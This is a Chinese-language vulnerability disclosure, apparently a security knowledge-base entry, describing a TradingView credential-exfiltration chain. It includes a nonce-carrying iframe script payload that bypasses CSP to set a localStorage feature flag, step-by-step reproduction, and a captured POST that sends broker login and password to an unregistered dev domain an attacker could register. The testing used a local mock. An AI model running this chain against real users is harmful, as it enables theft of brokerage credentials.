# 客户端 feature flag 把券商凭据指向可被抢注的 dev 域（TradingView TOKENIZE）

## 适用面 / 根因

生产 chunk 里「连哪台后端」由前端 feature flag 决定，且 flag 存在浏览器可写的 localStorage 命名空间：

```js
r = isFeatureEnabled("broker_TOKENIZE_dev");
addBroker(n, {
  requestsEnvironmentConfig: {
    liveUrl: r ? "https://api.tokenize-dev.com/tv/" : "https://api.tokenize.exchange/tv/"
  },
  authorizationType: "password",
  rest: { sensitiveFields: ["login", "password"] }   // 表单字段原样进 body
});
```

三个设计缺陷叠加成链：
1. 端点选择在**客户端**，服务端不下发、不校验；
2. flag 可被**同源任意 JS**（不需要 init-script / 不需要扩展）写入并跨 reload 持久化；
3. dev 端点是一个**未注册 apex**（2026-11-19：Verisign RDAP 404、DNS NXDOMAIN），任何第三方零成本即可注册并持 DV 证书收取全部投递到该域的明文券商凭据。
且客户端没有降级逻辑：dev 端点 TLS 失败时不回退生产端点，只重试。

## 前置条件（缺一不成立）

- ① 受害者已在 www.tradingview.com 登录，并在 /chart/ 主动点 Trade → Show all brokers → TOKENIZE(BETA) 连接券商（凭据由受害者亲手输入，不是我们伪造）。
- ② 攻击者能在**同源** /chart/ 页面执行一段 JS。本任务的现实路径是已有的 stored HTML 注入原语：品种搜索 description ← Uniswap v4 链上代币元数据 → 下拉 dangerouslySetInnerHTML（见 kb id=35054 / 原 finding#180、#6730）。该原语本身被 CSP 挡住脚本，但**带上页面 nonce 的 `<script>`** 可以执行，而 srcdoc 里的内联脚本同样吃 nonce。
- ③ 攻击者注册 api.tokenize-dev.com 并配一张可用 DV 证书（免费 Let's Encrypt 足够）。
- 注意：注入做不到重定义 window.is_authenticated / window.user（二者 configurable:false），所以无法伪造登录态，必须靠受害者真的已登录 + 真的手点连接。

## 复现步骤

### 0) mock 环境
Python3 `ThreadingHTTPServer` 监听 `127.0.0.1:18443`，自签 HTTPS，按 Host 头分流三路并逐请求记录 method/host/path/body/headers：

| Host | 行为 |
|---|---|
| symbol-search.tradingview.com | 返回同 schema 的 symbol_search JSON，`description` 里塞 iframe srcdoc payload |
| api.tokenize-dev.com | 记录 POST body 并回 200（可加/去掉 ACAO 做对照） |
| api.tokenize.exchange | 记录任何到达的请求（用来证明没有 fallback） |

Playwright Chromium 启动参数：

```
--no-proxy-server
--ignore-certificate-errors
--host-resolver-rules="MAP symbol-search.tradingview.com 127.0.0.1:18443, MAP api.tokenize-dev.com 127.0.0.1:18443, MAP api.tokenize.exchange 127.0.0.1:18443"
```

> 纪律：不注册该域、不与真实 api.tokenize-dev.com 通信、不向真实端点投递任何凭据。

### 1) 取页面 nonce（匿名可预取）
```
GET /chart/?symbol=NASDAQ:AAPL HTTP/2
Host: www.tradingview.com
```
响应头 CSP `script-src` 含 `'nonce-<N>'`。无 sessionid cookie 的请求命中 CloudFront 共享缓存，所以 nonce 不是一次性的、可反复预取。

### 2) 页面内写 flag（不用 init-script）
symbol-search 的 mock 返回：
```
description = <iframe srcdoc="<script nonce=<N>>
  parent.localStorage.setItem('<PREFIX>.broker_TOKENIZE_dev','true');
  parent.__inj='ok';
</script>"></iframe>
```
在真实 /chart/ 页点页头品种搜索触发下拉渲染。观察：
- `window.__inj === 'ok'`
- localStorage 新增 `<PREFIX>.broker_TOKENIZE` / `.broker_TOKENIZE_dev` / `.TOKENIZE_beta`
- `window.TradingView.isFeatureEnabled('broker_TOKENIZE_dev') === true`

> 键名前缀别抄死值：现场执行 `Object.keys(localStorage).filter(k=>/featuretoggle/i.test(k))` 枚举真实键名（本环境日志里前缀被工具链串改过，语义是 feature toggle 命名空间下的 broker_TOKENIZE_dev）。

### 3) reload → 走真实表单
reload `/chart/?symbol=NASDAQ:AAPL`（flag 跨 reload 保留）→ 点 Trade → Show all brokers → **BETA** Tokenize → 出现真实表单：Tokenize username / Password / Connect。服务端不介入、无目录校验。

### 4) 点 Connect，抓原始外发请求
填我方自造测试值（示例 `login=tvp25068user`、`password=tvp25068pass`），mock 侧记录到：
```
POST /tv/authorize?locale=en
Host: api.tokenize-dev.com
Origin: https://www.tradingview.com
Content-Type: application/x-www-form-urlencoded
Sec-Fetch-Site: cross-site

locale=en&login=tvp25068user&password=tvp25068pass
```
无 OPTIONS 预检、无 Cookie；客户端还能读回 mock 的 200（回显 `Access token expiration is undefined`）。

## 对照实验（证明这不是「只发了个请求」）

| 变体 | 现象 | 结论 |
|---|---|---|
| mock 响应去掉 `Access-Control-Allow-Origin` | Console: `blocked by CORS policy: No 'Access-Control-Allow-Origin'`，但 mock **仍收到 7 次带明文 body 的 POST** | CORS 只拦读响应，拦不住凭据送达 |
| 不加 `--ignore-certificate-errors`（模拟攻击者还没配好证书） | `net::ERR_CERT_AUTHORITY_INVALID`，客户端 `Failed to fetch` 并重试 5 次；**api.tokenize.exchange 零请求** | 无 fallback / 无降级到生产端点 |

## 判据

- mock 侧出现 `Host: api.tokenize-dev.com` + body 含 `login=`/`password=` 的 POST；
- 且该请求由**真实 /chart/ 页、真实券商表单的 Connect 按钮**发出（Origin 为 https://www.tradingview.com，Sec-Fetch-Site: cross-site）。
- 仅「flags 为 true」「表单渲染出来」不算成立。

## 失败排查

- **注入没执行**：srcdoc 内联脚本缺 nonce → CSP 静默拦截，window 标志 undefined、验证域零请求。补 `nonce=<N>`（N 必须取自当前响应头）。
- **flag 不生效**：键名前缀猜错，或写在了别的 origin（symbol-search 域写 parent 才落到 www）。现场枚举 localStorage 键名。
- **表单仍是生产端点**：只 reload 了 iframe，没 reload 顶层 /chart/；flag 在 chunk 初始化时读取，必须 reload 后才走 dev 分支。
- **误判「注入能伪造登录」**：window.is_authenticated / window.user 是 configurable:false，重定义会失败；必须受害者真登录。
- **抓不到请求**：浏览器走了系统代理，`--host-resolver-rules` 失效 → 请求打到真实域名。必须 `--no-proxy-server`。

## 证伪条件（什么时候这条就作废）

- api.tokenize-dev.com 被 TradingView 或他人注册并启用（此时不再是「可抢注」，但「凭据外发到非自有 but 非授权域」仍需重评）；
- chunk 改为只连自有域、或 flag 被移除 / 移到服务端下发 / localStorage 不再生效；
- TOKENIZE(BETA) 从券商目录移除，连接表单不再可达。

## 关联条目

- kb id=35054（tradingview-symbol-search-stored-html-injection-uniswap-toke）：本条依赖的**投递原语**，含如何把任意 HTML 落进 /chart/ 品种搜索下拉、以及原语为何被 CSP 阻断脚本（本条用 nonce 绕开该阻断）。
- 本条与 id=35054 的区别：id=35054 的成品是「同源 HTML 注入 / 钓鱼覆盖」；本条成品是**凭据外发到开发者可控域**，链条更长、失败面（CORS/TLS/登录态）更多，二者不要互相替代。